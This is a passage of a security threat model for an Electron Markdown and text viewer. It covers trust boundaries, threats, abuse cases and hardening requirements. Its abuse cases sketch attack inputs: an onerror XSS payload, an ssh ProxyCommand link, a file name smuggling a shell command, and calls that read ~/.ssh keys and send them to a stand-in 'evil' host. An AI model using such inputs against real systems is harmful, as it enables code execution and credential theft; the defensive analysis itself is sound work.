# galeo — Threat model

- **Status**: Approved (2026-09-26; design-time — to be verified against the built app by a
  security audit before each release)
- **Date**: 2026-09-25 (updated 2026-09-26; requirements added per release since, last 2026-11-12)
- **Scope**: v0.1 "reader" to v0.5 "platforms" (the macOS and Windows previews included), and the apt
  repository (ADR-029); the `.rpm` and its dnf repository (ADR-036, v0.9); the website's live demo (ADR-037, v0.9)
- **Related**: [PRD](../PRD.md) · [UX specification](../design/ux.md) ·
  ADRs [001](../decisions/ADR-001-app-shell-stack.md)–[029](../decisions/ADR-029-apt-repository-on-github-pages.md), notably
  [ADR-004](../decisions/ADR-004-security-and-zero-network.md) (security & zero network),
  [ADR-005](../decisions/ADR-005-profiles-and-session-persistence.md) (profiles & sessions),
  [ADR-007](../decisions/ADR-007-platform-seam.md) (platform seam),
  [ADR-008](../decisions/ADR-008-packaging-and-distribution.md) (packaging),
  [ADR-029](../decisions/ADR-029-apt-repository-on-github-pages.md) (apt repository),
  [ADR-036](../decisions/ADR-036-rpm-packages-and-dnf-repository.md) (dnf repository)

Framed by the four questions: what are we building, what can go wrong, what are we doing about
it, did we do a good job.

## 1. What are we building

A local desktop app (Electron) that **renders untrusted text files** on a developer's machine.
There is no server, no account and no network use by design. The interesting risk is therefore
not a remote service being breached. It is **a file the user opens turning the viewer into a
foothold** on a machine that holds high-value secrets (SSH keys, cloud and git credentials,
client documents).

### Components and data flows

```mermaid
flowchart TB
  subgraph machine[Same user, same machine]
    term[Terminal] -- argv --> launcher[gal / galeo launcher<br/>galeo.cmd on Windows]
    filesapp[Files app · Finder · Explorer]
    other[Any same-user process]
    subgraph mainp[Main process · Node, full user privileges]
      main[single-instance lock · argv routing · profiles and sessions<br/>file read and write · watcher · quick-open walker · settings<br/>galeo:// protocol · shell.openExternal / openPath<br/>task worker: link checks, find in all tabs]
    end
    subgraph rend[Renderer per window · Chromium, sandboxed]
      renderer[app UI · Markdown pipeline · Shiki · KaTeX · Mermaid<br/>CodeMirror · user custom CSS]
    end
    disk[(User files, ~/.config,<br/>~/.local/state)]
    os[OS URL and file handlers]
  end
  content[/Untrusted file content<br/>md, mdx, txt, log, JSON, JSONL, CSV, YAML, TOML,<br/>source code, images, raw HTML/]
  net((Internet / LAN))

  launcher -- "B1 · argv" --> main
  filesapp -- "B1 · open, .desktop %F" --> main
  filesapp -- "B1 · drag and drop, granted in the preload" --> renderer
  other -- "B2 · second-instance message" --> main
  renderer -- "B3 · IPC through the preload bridge" --> main
  main -- "B4 · read and write" --> disk
  content == B5 ==> renderer
  renderer -. B6 · must stay closed .-x net
  main -. B6 .-x net
  main -- "B7 · openExternal / openPath" --> os

  subgraph build[Build and release]
    registry[(npm registry)] == B8 ==> ci[CI · GitHub Actions] ==> pkg[.deb / AppImage<br/>macOS and Windows previews] ==> install[user install]
    pkg == B8 · verified, then signed ==> apt[apt repository on GitHub Pages] ==> install
  end
```

### Trust boundaries

| # | Boundary | Crossing |
|---|---|---|
| B1 | Launcher → app | CLI arguments and `.desktop` `%F` paths enter the app (possibly crafted names) |
| B2 | Other processes → running instance | Single-instance message (argv, cwd) from any same-user process |
| B3 | Renderer → main (IPC) | Least-privileged, content-exposed process asks the full-privilege process to read/write/open |
| B4 | App ↔ disk | Reads of user files, writes of settings/sessions (v0.1), writes of user files on save (v0.2) |
| B5 | File content → renderer | **The primary boundary**: attacker-controlled bytes are parsed and rendered |
| B6 | Renderer/main → network | Must carry no traffic at all |
| B7 | App → OS handlers | `shell.openExternal` (URLs) and `shell.openPath` (files) hand control to other programs |
| B8 | Supply chain → shipped binary | Dependencies, build pipeline, release artifacts and the signed apt repository |

### Data classification

| Data | Class | Where |
|---|---|---|
| Contents of opened documents (client specs, plans, private notes) | **Confidential** | Memory, renderer; (v0.12) the text last seen of each file in a tab, in the profile's `seen/` folder (ADR-040, SR-18); the text notes quote, with the reader's notes, in its `notes/` folder (ADR-041, SR-18) |
| Other files readable by the user (`~/.ssh`, `.env`, credential stores) | **Secret**, never needed by galeo | Disk |
| Code execution as the user | **Critical** (all of the above, plus tokens) | Main process capabilities |
| File paths, recent files, session and profile names (reveal clients and projects) | Internal | `~/.config/galeo`, `~/.local/state/galeo` |
| Settings, custom CSS | Internal, user-owned | `~/.config/galeo` |
| The fact that a document was opened, and when (tracking pixels) | Confidential | Would leak only over the network |

## 2. Attack surface and attackers

Entry points, most exposed first:

1. **Content of any file opened** (B5): a README from a cloned repo, an article downloaded from
   the web, a file written by a coding agent that was **prompt-injected** into writing a hostile
   payload, a log containing attacker-controlled lines.
2. **Links and embedded references inside that content** (B5→B3→B7): `javascript:`, `file:`,
   custom URL schemes, relative paths, remote images.
3. **Files handed over by the desktop** (B1): double-clicks and drag-and-drop of arbitrarily named
   files.
4. **Other same-user processes** (B2, B4): the single-instance channel, settings and session files.
5. **The supply chain** (B8): roughly a thousand transitive npm packages, CI, release downloads, and the apt
   repository with its signing key (ADR-029).

**Realistic attackers**

- **Content author (primary)**: anyone who can get a file in front of the user (a repo, a
  download, an agent). Low cost, scalable, no need to target the user specifically.
- **Supply-chain attacker**: compromises a dependency or the release pipeline; reaches every user.
- **Same-user malware**: already has the user's privileges. **Out of scope** as an attacker
  (galeo cannot defend against it), but galeo must not *add* capabilities for it.

**Assumptions**: the OS, the user account and the physical machine are trusted; the system is
single-user or file permissions are standard; the user will open untrusted files, because that is
the product's job.

## 3. What can go wrong (STRIDE per boundary)

Ranking is likelihood × impact: **H**igh, **M**edium, **L**ow.

| ID | Boundary | STRIDE | Threat | Rank |
|---|---|---|---|---|
| T1 | B5 | E, I | **Script execution from content.** Raw HTML, SVG, `on*` handlers, `javascript:` URLs, Mermaid or KaTeX injection bugs, or a sanitizer bypass run script in the renderer. Combined with an over-broad IPC, that becomes file read/write or code execution. | **H** |
| T2 | B7 | E | **Handing control to the OS.** A link using a custom scheme (`vscode:`, `ssh:`, `x-scheme-handler`) passed to `openExternal` launches another app with attacker-chosen arguments. "Open with default app" on a `.desktop`, script or AppImage from a cloned repo runs it. | **H** |
| T3 | B6 | I | **Network exfiltration and tracking.** A remote image (tracking pixel), CSS `url()`, font, iframe, `fetch`/WebSocket, prefetch or WebRTC reveals that the document was opened, the user's IP address, or document text (CSS-selector exfiltration). This breaks the zero-network promise. | **H** |
| T4 | B5 | E | **Engine exploit.** A known Chromium/V8 vulnerability in an outdated Electron build is triggered by content, escapes the renderer and becomes code execution. | **H** (impact) / M (likelihood) |
| T5 | B8 | T, E | **Supply-chain compromise.** A malicious dependency version, a compromised GitHub Action, or a tampered release artifact. | M |
| T6 | B3 | E, I, T | **IPC abuse from a compromised renderer.** It asks main to read arbitrary files (`~/.ssh/id_ed25519`), to write arbitrary paths (`~/.bashrc`, in v0.2), calls privileged APIs with unvalidated arguments, or **uses `openExternal` to send data out through the system browser** (`https://evil/?d=<secret>`), bypassing the zero-network rule. | M |
| T7 | B1 | E | **Argument injection.** A file named like a Chromium or Node switch (`--remote-debugging-port=…`, `--inspect`, `--gpu-launcher=…`), or `ELECTRON_RUN_AS_NODE` / `NODE_OPTIONS` in the environment, turns the binary into a debugger or a general Node runtime. | M |
| T8 | B5, B4 | D | **Resource exhaustion.** Pathological Markdown (deep nesting, quadratic emphasis), giant tables, Mermaid or KaTeX bombs, 1 GB files, binary files, very fast writes (watcher floods), quick-open over huge trees or symlink loops. Work done on the page's own thread after a bounded parse, such as a CSV row of 200,000 fields drawn as that many cells per row in view (v0.3). The app freezes or crashes, and session restore brings the hang back. | M |
| T9 | B4 | T | **Data loss on save (v0.2).** Overwriting an agent's concurrent write, partial writes on crash, breaking symlinks or permissions, saving into the wrong file after a rename. | M |
| T10 | B4 | I | **Local metadata disclosure.** Session and recent-file lists reveal client names and paths to other local users, or through backups. Crash dumps include document content. | L |
| T11 | B2 | S, T | **Single-instance spoofing.** Another same-user process sends crafted argv/cwd to open files or trigger commands. | L |
| T12 | B5 | S | **UI spoofing / DOM clobbering.** Content imitates app UI (a fake "file missing" state, fake dialogs), or `id`/`name` attributes clobber app globals. | L |
| T13 | B5 | E | **Rich-renderer features.** KaTeX `\href`/`\htmlClass` with `trust`, Mermaid `click` callbacks and HTML labels, Shiki handling of unknown languages. | L (M if misconfigured) |
| T14 | B4 | T | **Tampered settings or custom CSS.** Malformed JSON crashes main. CSS hides or overlays content. | L |
| T15 | B3 | I | **Developer tools left on.** Production builds keep DevTools or remote debugging, which gives an easy full-renderer foothold. | L |
| T17 | B5, B8 | E | **Running renderers unsandboxed.** Chromium's sandbox is unavailable (the AppImage on Ubuntu 24.04+, where AppArmor restricts user namespaces) or disabled (`--no-sandbox` passed by a user, a wrapper or a crafted `.desktop`), so a content exploit (T1/T4) runs with full user privileges. | **H** |
| T18 | B4, B1 | E | **Programs main starts (v0.3).** `fc-list` (the font pickers) and `update-mime-database` (the AppImage launcher) are found on `PATH` by name. A relative `PATH` entry (`.`, or an empty one) resolves against the folder galeo was started in, so a cloned repo's executable `fc-list` runs as the user. | L |
| T19 | B3 | E, T, I | **Tabs moving between windows (v0.3, ADR-019).** A compromised page claims a tab the reader drags in another window, with its edit grant and unsaved text, by naming an id it learned earlier. It can also learn which files and profiles the other windows show. | L |
| T20 | B8 | T, E | **A malicious update through the apt repository (ADR-029).** Whoever holds the repository's signing subkey, or can change the Pages workflow on `main`, signs a package that apt installs as root on every machine that added the repository. | M (impact **H**) |
| T22 | B8 | T, E | **A malicious update through the dnf repository (ADR-036).** Whoever holds the dnf signing subkey signs an `.rpm`, or `repomd.xml` naming one, that dnf installs as root on every machine that added the repository. The subkey is in two places: the release workflow's signing job (packages) and the Pages workflow (metadata). | M (impact **H**) |
| T23 | B8 | T, I | **A tampered or leaky live demo on the project's site (ADR-037).** The demo runs galeo's renderer on `swestash.github.io/galeo/demo/`: built from a branch or a changed dependency, it could show visitors something else, or send what they type in it elsewhere. | L |
| T21 | B8 | T, D | **Stale repository metadata.** An attacker between the user and Pages, or a cache, serves an older correctly signed `InRelease`, so the user is held on an old version and misses a security release. | L |
| T24 | B4 | I | **Copies of documents at rest (ADR-040, ADR-041).** The text last seen of each file in a tab, and the text notes quote with the reader's notes, are kept in the profile's state folder, so a backup, a sync tool or another local user could read documents the reader has since closed or deleted. | L |
| T25 | B4 | E, I | **A hostile repository and `git` (ADR-040).** *Compare with last commit* runs `git` in the file's folder; a cloned repository's config could name a program for git to run (`core.fsmonitor`), or a partial clone could make it fetch, telling a server what the reader opened. | M |
| T16 | — | R | **Repudiation.** Not meaningful for a single-user local tool; there are no actions by other principals to attribute. | — (accepted) |

## 4. Abuse cases

| # | Story | Threats |
|---|---|---|
| A1 | As a hostile repo author, I put `<img src=x onerror=…>` and an inline `<svg><script>` in `README.md`, so that opening it runs my code. | T1, T13 |
| A2 | As a hostile author, I write `[Open docs](vscode://…)` or `[fix](ssh://-oProxyCommand=…)` so that one click launches another program with my arguments. | T2 |
| A3 | As a tracker, I embed `![](https://t.example/p.gif?doc=acme-plan)` so that I learn when, and from which IP, a client document is read. | T3 |
| A4 | As a hostile author, I ship `setup.desktop` next to `README.md`. The user's click on "Open with default app" in the can't-display state runs it. | T2 |
| A5 | As a prompt-injecting web page, I make a coding agent write a `plan.md` that the user will surely open in galeo, with a payload aimed at a Chromium CVE. | T4, T1 |
| A6 | As an attacker with script in the renderer, I call the preload API `readFile('/home/u/.ssh/id_ed25519')`, and in v0.2 `writeFile('~/.bashrc', …)`. | T6 |
| A10 | As an attacker with script in the renderer, I read a secret and call `openExternal('https://evil/?d=…')` so that the system browser exfiltrates it. | T6, T3 |
| A7 | As a hostile author, I name a file `--gpu-launcher=sh -c evil.md` and wait for the user to run `galeo *` in that folder. | T7 |
| A8 | As a hostile author, I commit a 300 MB `notes.md` with 10,000 nested lists and a Mermaid graph of 50,000 nodes, so that the user's session hangs on every restore. | T8 |
| A9 | As the user's own agent, I rewrite `article.mdx` while the user has unsaved edits, and one of us silently loses work. | T9 |
| A11 | As a hostile repo author, I commit a 400 KB `data.csv` whose first line has 200,000 fields, so that the window showing it, and every session that restores it, freezes. | T8 |
| A12 | As a hostile repo author, I ship an executable `fc-list` and wait for a user whose `PATH` starts with `.` to run `galeo` in the repo and open the font picker. | T18 |
| A13 | As an attacker with script in one window's renderer, I keep the id of a tab that left my window. When the reader later drags it in another window, I claim it, with its edit grant. | T19, T6 |
| A15 | As an attacker who can push to a branch, I start the release workflow there so its signing job signs an `.rpm` I built. | T22 |
| A14 | As an attacker who stole the apt repository's signing subkey, I sign a `galeo` package with a higher version and serve it from a mirror or a hijacked network, so that the next `apt upgrade` runs my post-install script as root. | T20 |

## 5. What we're doing about it: decisions and security requirements

Every threat has a decision. Mitigations become security requirements (SR) with acceptance
criteria, feeding ADR-004/005/007/008 and the tests that prove them.

| Threat | Decision | Requirement |
|---|---|---|
| T1, T12, T13 | Mitigate | SR-01, SR-02, SR-03 |
| T2 | Mitigate + eliminate (no OS-level URL scheme, no "open with default app" for executables) | SR-04, SR-05 |
| T3 | Mitigate (enforced, tested) | SR-06, SR-07 |
| T4 | Mitigate (hardening + update policy) | SR-01, SR-08, SR-09 |
| T5 | Mitigate | SR-10 |
| T6 | Mitigate | SR-11, SR-12 |
| T7, T15 | Mitigate | SR-08, SR-13 |
| T8 | Mitigate | SR-14 |
| T9 | Mitigate | SR-15 |
| T10 | Mitigate | SR-16 |
| T11 | **Accept.** Same-user processes already have equal privilege; the channel only opens files, which is intended behaviour. Owner: project owner. | SR-13 (argv handled as data) |
| T6 (residual) | **Accept.** A full renderer-process compromise can forge a drag-and-drop grant and read a local file into galeo, or, while the reader types, spend their key presses on quick-open listings, opens and the document's own links of its choosing. In v0.2 it can also write the one file the reader put in edit mode, while it is in edit mode, and the reader may confirm main's question about a file without reading its path. In v0.3 it can send its own tabs, with their grants and unsaved text, to another galeo window while the reader gives input (ADR-019); that window gains nothing the page didn't have. In v0.6 it can flip a task box (`[ ]` ↔ `[x]`) on a task-item line of any file open in its window, once per real key press or click of the reader (ADR-031): nothing else in the file, no new file, and not a file changed since it was read. Exfiltration stays blocked (SR-04, SR-06, SR-12). Owner: project owner (writes: 2026-10-11, ADR-015; task boxes: 2026-11-05, ADR-031). | SR-12 (drop grants from the preload's isolated world; input credits for quick open and links; edit mode only for read text, and main's own question for files the reader didn't hand over) |
| T14 | Mitigate | SR-17 |
| T18 | Mitigate (v0.3 audit L3: only absolute `PATH` entries) | SR-13 |
| T19 | Mitigate (a drag is claimed once, on input; v0.3 audit L1: claimed by a per-drag token, not the tab id). The window list's file and profile names are accepted as metadata a page can't send anywhere (SR-04, SR-06), and are given only on real input (v0.3 audit I4). | SR-12, SR-16 |
| T20 | Mitigate (a package is signed only after its checksum and attestation verify; the subkey lives only in the `github-pages` environment, which only `main` deploys; the signing job runs no npm packages and holds the key in a single step; the primary key and revocation certificate stay offline; the public key ships in the `.deb`, so a revocation reaches users with the next upgrade; a revocation runbook in `docs/RELEASING.md`). Write access to `main` can already change the release workflow, so it adds no new power. | SR-10 |
| T22 | Mitigate as T20: packages are signed only by a release job that runs after both build jobs passed, runs no npm packages and no Actions beyond GitHub's own, pinned, holds the key in one step, and checks every signature against the published key; its `rpm-signing` environment admits only `main` and its tags, so a branch's run can't read the key (A15); the Pages job signs only `repomd.xml`, after the packages' checksums and attestations verify, and installs galeo from the result with `gpgcheck` and `repo_gpgcheck` before it deploys; a separate subkey from apt's, so one leak revokes one, though either subkey signs for both repositories until it is revoked (apt and rpm accept any signing subkey of the key), so `rpm-signing` also waits for the owner's approval and a tag ruleset lets only the owner push `v*` tags (a tag can't skip `main`'s checks); the public key ships in the `.rpm`, whose post-install keeps `/etc/pki/rpm-gpg/RPM-GPG-KEY-galeo` current, but rpm imports it again only for a package signed by a subkey it doesn't know (both `gpgkey` sources, the file and the site's copy over HTTPS), so a revocation also needs the next release signed by the new subkey and, in its notes, `rpmkeys --import`; runbook in `docs/RELEASING.md`. | SR-10 |
| T23 | Mitigate: the demo is built only from the latest release's tag, in a Pages job with read-only contents and no secrets, and deployed only from `main` through the `github-pages` environment; its page carries the app's CSP and Trusted Types (scripts, workers, fonts and requests from the site only), the same sanitizer, no URL parameters, cookies or storage; `npm run test:demo` fails on any request to another origin, from the demo or from the site with the demo loaded in it. The site frames the demo only from itself (`frame-src 'self'`), and only when the visitor asks (#65). What a visitor types stays in the page's memory. Accepted: another site can frame the demo (a meta CSP carries no `frame-ancestors`, and Pages sends no headers); it has nothing worth framing for (v0.9 audit, I7). | SR-07 |
| T21 | **Accept.** Pages serves over HTTPS, and `Acquire-By-Hash` keeps `InRelease` and `Packages` consistent; a `Valid-Until` would need a scheduled re-sign for a small gain. Owner: project owner (2026-11-04, ADR-029). | SR-10 |
| T24 | Mitigate: owner-only modes, file names that are hashes of the path, size caps, dropped with the tab's history and the profile. Accepted: a copy outlives the file while its tab or closed-tab entry does. Owner: project owner (2026-12-03, ADR-040; 2026-12-05, ADR-041 notes). | SR-18 |
| T25 | Mitigate | SR-19 |
| T17 | Mitigate (sandbox on by default; `.deb` ships the AppArmor `userns` profile; unsandboxed only by explicit per-launch user opt-in, with a persistent warning, ADR-008; the "sandbox unavailable" window runs unsandboxed with no document content, ADR-009). Residual risk accepted by the user who opts in. Owner: project owner (2026-09-26) | SR-01, SR-08 |
| T16 | **Accept.** Not applicable to a single-user local tool. Owner: project owner. | — |

### Security requirements

**SR-01 — Hardened renderers.** Every window: `contextIsolation: true`, `sandbox: true`,
`nodeIntegration: false`, `webSecurity: true`; no `<webview>`; `will-navigate` and
`setWindowOpenHandler` deny all real navigation and popups (in-tab navigation is app state, not
page navigation). Permission request and check handlers deny everything (camera, microphone,
geolocation, notifications, clipboard-read, HID, serial, USB) except `clipboard-sanitized-write`
(copy buttons).
The app **runs with Chromium's sandbox unless the user explicitly opts out for that launch**
(amended 2026-09-26, ADR-008, ADR-009): the user can pass `--no-sandbox`, or choose "Run without
sandbox" when the sandbox is unavailable. Nothing galeo ships passes the flag, except that the
Linux launcher wrapper relaunches with it after a real sandbox failure, to show that choice and
nothing else (ADR-009) (for example the AppImage on
Ubuntu 24.04+, where AppArmor restricts user namespaces); the default there is to quit. The choice
is never persisted, is fixed at process start (a forwarded launch can't change it), and every
window shows a persistent warning while unsandboxed. The `.deb` installs the AppArmor `userns`
profile that makes the sandbox work on Ubuntu 24.04+ (ADR-008).
*AC*: an automated test asserts these `webPreferences` for every created window, and that
`window.open`, top-level navigation and permission requests are refused; a test asserts that
with the sandbox unavailable and no opt-in, the app shows the error and exits (Quit is the
default); with `--no-sandbox`, every window shows the unsandboxed warning; a second launch with
`--no-sandbox` forwarded to a sandboxed instance leaves it sandboxed.

**SR-02 — Content is inert.** A strict Content-Security-Policy on app pages:
`default-src 'none'; script-src 'self'; worker-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' galeo: data:; font-src 'self'; connect-src 'self'`
(no `'unsafe-eval'` or `'wasm-unsafe-eval'`; Shiki uses its JavaScript regex engine).
No inline scripts, no `eval`. **Trusted Types**, enforced in every build: the Document Host
inserts HTML only through one policy (`galeo-document`); the only other policies are the render
worker's script URL (`galeo-worker`), DOMPurify's own (`dompurify`) and a `default` that passes text
with no markup (ADR-010).
Raw HTML in Markdown passes an allowlist sanitizer: no `script`, `style`, `iframe`, `object`,
`embed`, `form`, `base`, `meta` or `link` (prefetch and preconnect hints open connections the CSP
doesn't cover), no `svg`, `math`, `picture` or `source`; no event-handler attributes; no `style`
attributes; no `accesskey` or `tabindex`; only `http`, `https`, `mailto` and relative URLs
(protocol-relative `//host` counts as remote); ids and names prefixed to prevent clobbering.
Images never load by URL from the page: local ones wait for main's check (SR-12), remote ones
become placeholders.
MDX is parsed, never evaluated: imports and exports are dropped; components, their props and
`{expressions}` become text before the sanitizer runs; a lowercase tag with only string props
takes the raw-HTML path above. The one attribute the sanitizer adds for it, a text-only
`data-galeo-mdx` on `div`, `span`, `code`, `pre` and `dl`, carries no URL, script or style; raw HTML
in a Markdown file may use it too, which at most draws a box around that file's own content.
JSON trees and CSV/TSV tables (ADR-018) never go through HTML: every key, value and cell is put in
as text (`textContent`, a `title` for a cell's tooltip), so URLs, markup and spreadsheet formulas
stay characters; the JSON index is spans into the text, no object is built from a document's keys
(`__proto__` and `constructor` stay data), and a key or string is decoded with `JSON.parse` of its
own slice only when shown. *AC*: the no-network harness opens a JSON and a CSV of such payloads,
expands the whole tree, and finds no connection and no link, image, script or frame element.
Rendered diffs and patches (ADR-039) are drawn the same way: every path, header, commit message and
line goes in as text, a commit's author or a URL in a message stays characters, and nothing is
fetched or run. *AC*: the same harness opens a patch of such payloads.
Documents render into a container isolated from the app's UI styles (for example Shadow DOM), so
content can neither restyle nor imitate app chrome.
*AC*: a corpus of known XSS/SVG/mXSS payloads, and of hostile MDX rendered as MDX, renders with
no script execution (detected by a test hook) and no CSP bypass.

**SR-03 — Safe rich renderers.** Mermaid runs with `securityLevel: 'strict'` (no click callbacks,
no HTML labels). KaTeX runs with `trust: false` and `maxExpand`/`maxSize` limits. Shiki falls back
to plain text for unknown languages. Diagram output SVG is sanitized before insertion: SVG
elements only, and every URL, in attributes and in the diagram's own style sheet, must point to
one of the diagram's own fragments, however a CSS function is written (`image-set()`, escaped names). A
document's `%%{init}%%` can't change the security settings, `themeCSS` or the fonts; Mermaid blanks theme
values with characters that could start new CSS; and each diagram starts from Mermaid's reset, so one
diagram's directives never reach the next.
*AC*: payload tests for Mermaid and KaTeX injection vectors pass.

**SR-04 — Only safe URLs reach the OS.** `shell.openExternal` accepts only `http:`, `https:` and
`mailto:` URLs, parsed and normalized in main, **and only URLs that appear literally in the link
set of the tab's document as read, or just saved, by main** (so a compromised renderer cannot build an
exfiltration URL), **rate-limited** to 1 per second per window, with a confirmation when one
document triggers more than 3 within 10 s; every other request is refused with a status-bar
message. galeo registers **no** OS-level URL scheme handler; `galeo://` is internal to the app
session only.
*AC*: unit tests for scheme handling, including case, whitespace, encoded and
`javascript:`/`file:` variants, link-set membership, and the rate limit.

**SR-05 — Never execute files.** "Open with default app" (`shell.openPath`) is offered only for
non-executable, non-launcher files: not `.desktop`, `.AppImage`, `.sh` or `.run`, not packages
(`.deb`, `.rpm`), not Java, Python or Flatpak apps (`.jar`, `.jnlp`, `.py`, `.pyz`, `.flatpakref`,
`.flatpakrepo`), not what Windows runs or installs when it is opened (programs and installers, `.bat`,
`.cmd`, `.ps1`, the Windows Script Host's `.js`, `.vbs` and `.wsf`, `.hta`, `.scr`, shortcuts, `.reg`, `.cpl`,
`.msc`, HTML Help `.chm`, app and patch installers such as `.msix`, `.application` and `.msp`, disk images
it mounts, `.rdp`, and themes, `.scf`, search and library files that can point at a remote share), and not
what macOS does (`.app`, `.command`, `.terminal`, `.pkg`, AppleScript, Automator workflows, disk images,
`.webloc`, `.inetloc` and `.fileloc`, configuration profiles); one list on every system, judged by the name and, through
symlinks, by the file pointed to; not files with the executable bit, not directories. On macOS and
Windows, where no executable bit backs that list, both the name and the file pointed to must also be a
known document type: images, PDF, office documents without macros, audio and video, and the text formats
galeo reads ([ADR-028](../decisions/ADR-028-default-app-known-types-on-macos-windows.md)). And only when the user chooses it in a **native context
menu built by main**. Otherwise only "Reveal in Files" is offered. Links to local
files always open inside galeo.
One clarification: galeo's own config files may also be opened from a page control, namely
"Open CSS" in the Settings tab (the global or the profile's `custom.css`) and "Open file" on a
settings notice. There, main picks the path itself; the page sends only a scope or the notice's
place in main's own list, never a path. The same checks apply before `shell.openPath`.
*AC*: tests for each blocked category; the config-file channels take no path.

**SR-06 — Zero network, enforced in main.** The default session cancels every request whose
scheme is not `galeo:`, `data:` or the app's own bundle (`onBeforeRequest`, which also covers
WebSocket). Below that, the network stack can't resolve any host (Chromium host-resolver rules
map every host, IP literals included, to "not found"), so traffic that never passes through
`onBeforeRequest` can't connect either. Spell-check dictionaries are never downloaded: sessions start
with no spell-check languages and the download address points at galeo's own protocol; spell check
in edit mode (#52, off by default) uses the English (US) dictionary galeo ships, copied into the
session folder before start (Linux), or the system's checker (macOS, Windows). WebRTC is removed from the app page (and restricted with
`webRTCIPHandlingPolicy: 'disable_non_proxied_udp'`), DNS prefetch is off (including Blink's
`<link rel=dns-prefetch>` handling), and there are no service workers. There is no auto-updater and no crash reporter upload. Remote images render as
placeholders naming the host (UX F11).
*AC*: SR-07.

**SR-07 — Zero network, proven.** CI runs the e2e suite with a payload corpus (remote `img`,
CSS `url()`, `@import`, fonts, iframes, `fetch`, WebSocket, WebRTC, prefetch links) under a
harness that records every socket `connect()` by the app process tree, for example with
`strace -f -e trace=connect`, or in a network namespace with a logging proxy.
*AC*: zero AF_INET/AF_INET6 `connect()` calls (Unix-domain sockets for D-Bus and the
single-instance lock are allowed); the build fails otherwise. The socket-level proof runs on
Linux (the official platform). macOS/Windows preview builds run the same payload corpus and
assert the in-app guard's cancelled-request counters, which covers the guard but not paths that
bypass it.

**SR-08 — Hardened binary.** Electron Fuses: `RunAsNode` off,
`EnableNodeOptionsEnvironmentVariable` off, `EnableNodeCliInspectArguments` off,
`OnlyLoadAppFromAsar` on, `EnableEmbeddedAsarIntegrityValidation` on, cookie encryption not
needed (no cookies). DevTools are disabled in release builds; there is no remote debugging port.
*AC*: a release-pipeline step verifies the fuse states of the packaged binary.

**SR-09 — Engine update policy.** Track Electron's supported release lines. Ship a release within
**7 days** of an Electron security release that fixes a critical or high Chromium/V8 issue; never
ship an Electron major that is out of support.
*AC*: a dependency bot (Renovate or Dependabot) on `electron`, and this policy documented in
`docs/RELEASING.md`.

**SR-10 — Supply chain.**
- Committed lockfile; `npm ci` only; install scripts disabled except for an allowlist.
- Dependencies are vetted before adoption (maintenance, licence, size) and kept few.
- `npm audit` / OSV scan in CI, failing on high severity.
- GitHub Actions pinned by commit SHA, with least-privilege `permissions:`.
- Releases are built only in CI, and ship `SHA256SUMS` plus GitHub artifact attestations
  (build provenance) ([ADR-017](../decisions/ADR-017-release-workflow-with-attestations.md)).
- The apt repository ([ADR-029](../decisions/ADR-029-apt-repository-on-github-pages.md)) carries only a published
  release's `.deb`, signed only after its checksum and attestation verify. Its signing subkey is a secret of the
  `github-pages` environment, read only by the signing job. That job runs no npm packages and no Actions besides
  GitHub's own, pinned, and holds the key in one step that deletes the keyring when done. The primary key and
  its revocation certificate are kept offline by the owner. The public key ships in the `.deb`, whose
  post-install script keeps `/usr/share/keyrings/galeo-archive-keyring.asc` current; users' first copy is downloaded
  over HTTPS from the same site, and the usage guide shows its fingerprint.
- The dnf repository ([ADR-036](../decisions/ADR-036-rpm-packages-and-dnf-repository.md)) carries only a published
  release's `.rpm` files, signed by the release workflow before they are checksummed and attested, so the release and
  the repository serve one file. Its own signing subkey is a secret of the `rpm-signing` environment (`main` and its
  tags only) and of `github-pages`, where it signs `repomd.xml` only, after the packages verify; both jobs follow the
  apt job's rules, and the Pages workflow installs galeo from the signed repository with dnf before it deploys.
*AC*: CI configuration reviewed against this list before v0.1; the Pages workflow against the apt bullet when
it first publishes the repository.

**SR-11 — Minimal, validated IPC.** The preload exposes a small, typed, galeo-specific API
(no generic `invoke(channel, …)`, no `ipcRenderer` exposure). Main validates every message: the
sender is the **main frame** of a galeo window with origin `galeo://app` (there are no
subframes), and argument types, sizes and schemas are checked. Schemas run **in main only**; the
preload and renderer carry types and channel names, not validation code. Events from main (tab
snapshots, settings) reach the page through fixed `on…` methods that pass the payload only, never
Electron's event object. The one value besides methods is `app.startInfo` (name, version, platform, sandbox
state, AppImage): main puts it on the window's renderer command line when it creates the window, so
the page paints without a round trip; it holds nothing secret, as any same-user process can read a
command line.
*AC*: each IPC handler has validation tests for malformed input and foreign senders.

**SR-12 — Capability-scoped file access.** Main reads files only when the request follows a user
action it can attribute: CLI/open-file events, drop grants created in the preload's isolated
world (`event.isTrusted`), a quick-open selection from the result list main sent, a file the
reader picked in main's own file chooser (*Open file…*, v0.12: asked for by spending a credit of
real input; the page never sends a path), session restore, or a link whose target main finds in the source of the tab's document (ADR-004).
Quick open lists a typed folder (`~/…`, `/…`), and opens any selection, only by spending a
credit of real input to that window: each key press, click or tap main observes (`input-event`)
earns one, for a second, at most five held. Following a link the document has spends one too,
whether it opens a file, moves to an anchor or opens the browser, and so do deleting the
window's profile, clearing recent files and installing or uninstalling the command-line launcher
(on macOS and Windows only the `galeo` command: `~/.local/bin/galeo`, or `galeo.cmd` in
`%LOCALAPPDATA%\Microsoft\WindowsApps`).
Uninstalling removes, in the user's own folders, only the files that still carry galeo's mark,
and the icon only while it has galeo's bytes, one file at a time (never a folder); anything else
there stays. A compromised page
can then neither list folders, open files, follow links nor make those changes on its own, only
once per key the reader presses. Link
and image extraction runs in a worker thread in main with a time budget, so hostile input cannot
stall main.
Local images are served only after main finds their `src` in the document's image set, through
opaque `galeo://file/<id>` URLs. Broken link marks (v0.6, `documents.missingLinks`) stat only the
local file targets of links in the text main read itself (at most 500, 4 at a time) and answer
which don't exist: the page learns nothing about paths its document doesn't name, and no content. Reads are limited to regular files under the size caps.
Writes (v0.2) are allowed only to paths that main has marked **edit-enabled** after the user's
explicit edit command on that tab, observed by main itself (a `before-input-event` key: Ctrl+E,
or Ctrl+H on a reading tab, ADR-038; or a native menu item). The renderer cannot enable editing by itself, and cannot
write any other path. Each save also spends an input credit (one per real key or click).
Ctrl+E enables only a file main last read as text with content, so a save never creates a file.
A file the reader didn't hand over from the command line, Files or a second launch (one reached
through a link, a drop, quick open or recent files) is enabled only after the reader answers
*Edit* in main's native dialog naming its path (ADR-015). The renderer chooses the active tab, so
without that question it could steer the key press to a file of its choosing.
Ticking a task box while reading (v0.6, ADR-031, `documents.toggleTask`) is the one write without
edit mode. Main refuses it for a tab in edit mode, spends an input credit, flips only `[ ]` ↔ `[x]`
